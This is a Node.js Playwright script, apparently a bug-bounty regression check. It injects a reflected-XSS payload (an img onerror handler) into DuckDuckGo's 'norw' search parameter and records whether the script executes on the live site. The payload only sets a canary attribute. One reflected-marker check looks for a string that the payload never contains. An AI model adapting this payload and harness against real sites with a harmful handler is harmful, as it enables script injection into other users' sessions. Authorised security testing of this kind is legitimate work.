#!/usr/bin/env node
import fs from "node:fs/promises";
import { chromium } from "playwright";

const marker = "EXECUTED_20261226_NORW_1B7D";
const reflectedMarker = "DDG_NORW_XSS_CANARY_20261226_1B7D";
const payload =
  "\"><img id=ddg-norw-canary src=ddg-norw-canary-missing.png " +
  "onerror=\"document.documentElement.dataset.ddgSearchXss='" + marker + "'\">";
const target =
  "https://duckduckgo.com/?q=a&norw=" + encodeURIComponent(payload);

const result = {
  test: "single reflected-XSS regression check using historical norw parameter",
  target,
  marker,
  status: null,
  contentType: null,
  contentSecurityPolicy: null,
  finalUrl: null,
  finalHost: null,
  payloadElementPresent: false,
  payloadAttributePresent: false,
  reflectedMarkerPresent: false,
  scriptExecuted: false,
  cspViolations: [],
  error: null,
};

let browser;
try {
  browser = await chromium.launch({ headless: true });
  const context = await browser.newContext({
    ignoreHTTPSErrors: false,
    javaScriptEnabled: true,
    serviceWorkers: "block",
  });
  const page = await context.newPage();

  await page.addInitScript(() => {
    window.__ddgCspCanary = [];
    document.addEventListener("securitypolicyviolation", (event) => {
      window.__ddgCspCanary.push({
        directive: event.violatedDirective,
        blockedURI: event.blockedURI,
      });
    });
  });

  await page.route("https://duckduckgo.com/**", (route) =>
    route.continue({
      headers: {
        ...route.request().headers(),
        "x-bug-bounty": "HackerOne-vincent0714",
      },
    }),
  );

  const response = await page.goto(target, {
    waitUntil: "domcontentloaded",
    timeout: 45000,
  }).catch((error) => {
    result.error = String(error);
    return null;
  });

  if (response) {
    const headers = response.headers();
    result.status = response.status();
    result.contentType = headers["content-type"] ?? null;
    result.contentSecurityPolicy = headers["content-security-policy"] ?? null;
  }
  result.finalUrl = page.url();
  try {
    result.finalHost = new URL(result.finalUrl).hostname;
  } catch {
    result.finalHost = null;
  }

  await page.waitForTimeout(3000).catch(() => {});
  const state = await page.evaluate(() => {
    const img = document.getElementById("ddg-norw-canary");
    return {
      payloadElementPresent: Boolean(img),
      payloadAttributePresent: Boolean(img?.getAttribute("onerror")),
      reflectedMarkerPresent: document.documentElement?.outerHTML?.includes(
        "DDG_NORW_XSS_CANARY_20261226_1B7D",
      ) ?? false,
      scriptExecuted:
        document.documentElement?.dataset?.ddgSearchXss ===
        "EXECUTED_20261226_NORW_1B7D",
      cspViolations: window.__ddgCspCanary ?? [],
    };
  }).catch((error) => {
    result.error = result.error ?? String(error);
    return null;
  });

  if (state) Object.assign(result, state);
} catch (error) {
  result.error = String(error);
} finally {
  if (browser) await browser.close();
}

result.classification = result.scriptExecuted
  ? "REFLECTED_SCRIPT_EXECUTED_ON_DUCKDUCKGO_ORIGIN"
  : result.payloadElementPresent
    ? "PAYLOAD_ELEMENT_PRESENT_BUT_SCRIPT_NOT_EXECUTED"
    : "NOT_REPRODUCED";

await fs.mkdir("evidence", { recursive: true });
await fs.writeFile(
  "evidence/search-norw-xss-canary.json",
  JSON.stringify(result, null, 2) + "\n",
  "utf8",
);
console.log(JSON.stringify(result, null, 2));
